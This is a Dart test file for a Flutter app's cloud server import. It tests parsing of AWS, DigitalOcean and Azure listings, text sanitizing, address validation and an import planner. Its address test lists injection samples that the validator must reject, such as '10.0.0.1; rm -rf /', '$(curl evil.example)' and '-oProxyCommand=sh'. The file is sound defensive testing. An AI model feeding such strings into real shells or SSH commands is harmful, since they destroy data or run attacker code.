import 'dart:convert';
import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:handu_link/core/errors/app_exception.dart';
import 'package:handu_link/domain/entities/entities.dart';
import 'package:handu_link/features/cloud/cloud_import_plan.dart';
import 'package:handu_link/features/cloud/cloud_models.dart';
import 'package:handu_link/features/cloud/cloud_parsers.dart';

String fixture(String name) => File('test/fixtures/cloud/$name').readAsStringSync();

void main() {
  group('text and addresses', () {
    test('control characters, escapes and bidi overrides are removed', () {
      expect(CloudParsers.text('\u001b]0;owned\u0007\u001b[31mred\u001b[0m'), 'red');
      expect(CloudParsers.text('line\nbreak\u0000nul'), 'line break nul');
      expect(CloudParsers.text('evil\u202Etxt.exe'), 'evil txt.exe');
      expect(CloudParsers.text('  '), isNull);
      expect(CloudParsers.text(42), isNull);
      expect(CloudParsers.text('A' * 500)!.length, CloudParsers.maxNameLength);
    });

    test('only host names and IP addresses are addresses', () {
      expect(CloudParsers.address('10.0.0.1'), '10.0.0.1');
      expect(CloudParsers.address('2001:db8::7'), '2001:db8::7');
      expect(CloudParsers.address('ec2-1-2-3-4.compute.amazonaws.com'), 'ec2-1-2-3-4.compute.amazonaws.com');
      for (final bad in [
        '10.0.0.1; rm -rf /',
        r'$(curl evil.example)',
        '-oProxyCommand=sh',
        'a b',
        '',
        'host*',
        '`id`',
        'x' * 300,
        ' 10.0.0.1',
      ]) {
        expect(CloudParsers.address(bad), isNull, reason: bad);
      }
      expect(CloudParsers.address(['10.0.0.3']), isNull);
      expect(CloudParsers.address(null), isNull);
    });
  });

  group('AWS', () {
    test('instances with names, addresses and states', () {
      final listing = CloudParsers.servers(CloudProvider.aws, fixture('aws_ec2_describe_instances.json'));
      expect(listing.servers, hasLength(2));
      final web = listing.servers.first;
      expect((web.id, web.name, web.state, web.region), ('i-0a1b2c3d4e5f60001', 'web-1', 'running', 'eu-west-1a'));
      expect((web.publicIp, web.privateIp), ('203.0.113.10', '10.0.1.15'));
      expect(web.publicDns, 'ec2-203-0-113-10.eu-west-1.compute.amazonaws.com');
      expect(web.tags, ['env=prod']);
      final worker = listing.servers.last;
      expect(worker.publicIp, isNull);
      expect(worker.publicDns, isNull, reason: 'an empty name is no address');
      expect(worker.addressFor(AddressChoice.publicIp), '10.0.2.20', reason: 'falls back to the private address');
    });

    test('a hostile listing yields only clean text and no unsafe address', () {
      final listing = CloudParsers.servers(CloudProvider.aws, fixture('aws_ec2_describe_instances_hostile.json'));
      // The entry whose InstanceId is a number is skipped.
      expect(listing.skipped, 1);
      expect(listing.servers.map((s) => s.id), ['i-0000000000000bad1', 'i-0000000000000bad2', 'i-0000000000000bad4']);
      final first = listing.servers[0];
      expect(first.name, 'red');
      expect(first.hasAddress, isFalse);
      expect(listing.servers[1].name, 'line break nul');
      expect(listing.servers[1].hasAddress, isFalse);
      expect(listing.servers[2].name.length, CloudParsers.maxNameLength);
      expect(listing.servers[2].privateIp, '10.0.0.4');
      for (final s in listing.servers) {
        for (final field in [s.id, s.name, s.region, s.state, ...s.tags]) {
          expect(field, isNot(matches(RegExp('[\u0000-\u001F\u007F]'))));
        }
      }
    });

    test('the caller identity', () {
      final account = CloudParsers.account(CloudProvider.aws, fixture('aws_sts_get_caller_identity.json'));
      expect(account.identity, 'arn:aws:iam::123456789012:user/example');
      expect(account.rows.map((r) => r.$1), ['Identity', 'Account', 'User id']);
    });

    test('a listing of the wrong shape is refused', () {
      expect(
        () => CloudParsers.servers(CloudProvider.aws, '[]'),
        throwsA(isA<AppException>().having((e) => e.kind, 'kind', FailureKind.validation)),
      );
      expect(() => CloudParsers.servers(CloudProvider.aws, 'not json'), throwsA(isA<AppException>()));
      expect(() => CloudParsers.account(CloudProvider.aws, '{}'), throwsA(isA<AppException>()));
    });

    test('at most 5000 servers are kept and duplicates are skipped', () {
      final instances = [
        for (var i = 0; i < CloudParsers.maxServers + 10; i++)
          {'InstanceId': 'i-${i.toString().padLeft(8, '0')}', 'PrivateIpAddress': '10.0.0.1'},
      ];
      instances.insert(1, {'InstanceId': 'i-00000000', 'PrivateIpAddress': '10.0.0.2'});
      final json = jsonEncode({
        'Reservations': [
          {'Instances': instances},
        ],
      });
      final listing = CloudParsers.servers(CloudProvider.aws, json);
      expect(listing.servers, hasLength(CloudParsers.maxServers));
      expect(listing.truncated, isTrue);
      expect(listing.skipped, 1);
    });
  });

  group('DigitalOcean', () {
    test('droplets with public and private addresses', () {
      final listing = CloudParsers.servers(CloudProvider.digitalOcean, fixture('doctl_compute_droplet_list.json'));
      expect(listing.servers.map((s) => s.id), ['3164444', '3164445']);
      final db = listing.servers.first;
      expect((db.name, db.region, db.state), ('db-1', 'ams3', 'active'));
      expect((db.publicIp, db.privateIp), ('198.51.100.7', '10.110.0.3'));
      expect(db.defaultUser, 'root');
      expect(db.tags, ['prod', 'db']);
    });

    test('the account', () {
      final account = CloudParsers.account(CloudProvider.digitalOcean, fixture('doctl_account_get.json'));
      expect(account.identity, 'user@example.com');
    });
  });

  group('Azure', () {
    test('virtual machines with the first of several addresses', () {
      final listing = CloudParsers.servers(CloudProvider.azure, fixture('az_vm_list_details.json'));
      expect(listing.servers.map((s) => s.name), ['app-1', 'dev-1']);
      final app = listing.servers.first;
      expect(
        (app.publicIp, app.privateIp, app.publicDns),
        ('20.0.113.4', '10.1.0.4', 'app-1.westeurope.cloudapp.azure.com'),
      );
      expect(app.defaultUser, 'azureuser');
      expect(app.state, 'VM running');
      expect(listing.servers.last.privateIp, '10.2.0.5');
      expect(listing.servers.last.publicIp, isNull);
    });

    test('the subscription and user', () {
      final account = CloudParsers.account(CloudProvider.azure, fixture('az_account_show.json'));
      expect(account.identity, 'user@example.com');
      expect(account.rows.map((r) => r.$1), contains('Subscription id'));
    });
  });

  group('commands', () {
    test('only read-only commands, with the scope as separate arguments', () {
      expect(CloudProvider.aws.identityArguments(scope: 'dev', region: 'eu-west-1'), [
        'sts',
        'get-caller-identity',
        '--output',
        'json',
        '--profile',
        'dev',
        '--region',
        'eu-west-1',
      ]);
      expect(CloudProvider.digitalOcean.listArguments(scope: 'team'), [
        'compute',
        'droplet',
        'list',
        '--output',
        'json',
        '--context',
        'team',
      ]);
      expect(CloudProvider.azure.listArguments(), ['vm', 'list', '--show-details', '--output', 'json']);
      expect(CloudProvider.azure.listArguments(region: 'x'), isNot(contains('--region')));
    });

    test('scopes and regions that look like options are refused', () {
      expect(CloudProvider.aws.validateScope('--debug'), isNotNull);
      expect(CloudProvider.aws.validateScope('a b'), isNotNull);
      expect(CloudProvider.aws.validateScope(''), isNull);
      expect(CloudProvider.aws.validateRegion('eu-west-1'), isNull);
      expect(CloudProvider.aws.validateRegion('eu west'), isNotNull);
    });
  });

  group('planner', () {
    final at = DateTime(2026);
    ConnectionProfile saved(String id, String host, {String source = 'dev@eu-west-1'}) => ConnectionProfile(
      id: 'c-$id',
      name: id,
      host: host,
      username: 'ec2-user',
      metadata: {CloudMetadata.provider: 'aws', CloudMetadata.id: id, CloudMetadata.source: source},
      createdAt: at,
      updatedAt: at,
    );
    const servers = [
      CloudServer(provider: CloudProvider.aws, id: 'i-1', name: 'new', publicIp: '1.1.1.1'),
      CloudServer(provider: CloudProvider.aws, id: 'i-2', name: 'same', publicIp: '2.2.2.2', privateIp: '10.0.0.2'),
      CloudServer(provider: CloudProvider.aws, id: 'i-3', name: 'moved', publicIp: '3.3.3.4'),
      CloudServer(provider: CloudProvider.aws, id: 'i-5', name: 'no address'),
    ];

    test('new, already imported, changed, missing and unusable rows', () {
      final rows = CloudImportPlanner.plan(
        CloudProvider.aws,
        servers,
        [
          saved('i-2', '10.0.0.2'),
          saved('i-3', '3.3.3.3'),
          saved('i-4', '4.4.4.4'),
          saved('i-9', '9.9.9.9', source: 'other@us-east-1'),
        ],
        addressChoice: AddressChoice.publicIp,
        source: 'dev@eu-west-1',
      );
      expect(
        {for (final r in rows) r.name: r.status},
        {
          'new': CloudRowStatus.newServer,
          'same': CloudRowStatus.alreadyImported,
          'moved': CloudRowStatus.addressChanged,
          'no address': CloudRowStatus.noAddress,
          'i-4': CloudRowStatus.notInCloud,
        },
        reason: 'a server from another listing is not reported missing',
      );
      final moved = rows.firstWhere((r) => r.name == 'moved');
      expect(moved.address, '3.3.3.4');
      expect(rows.where((r) => r.actionable).map((r) => r.name), ['new', 'moved']);
    });

    test('a connection imported from another cloud is not matched', () {
      final other = saved(
        'i-1',
        '1.1.1.1',
      ).copyWith(metadata: {CloudMetadata.provider: 'azure', CloudMetadata.id: 'i-1'});
      final rows = CloudImportPlanner.plan(
        CloudProvider.aws,
        servers.take(1).toList(),
        [other],
        addressChoice: AddressChoice.publicIp,
        source: '@',
      );
      expect(rows.single.status, CloudRowStatus.newServer);
    });
  });
}
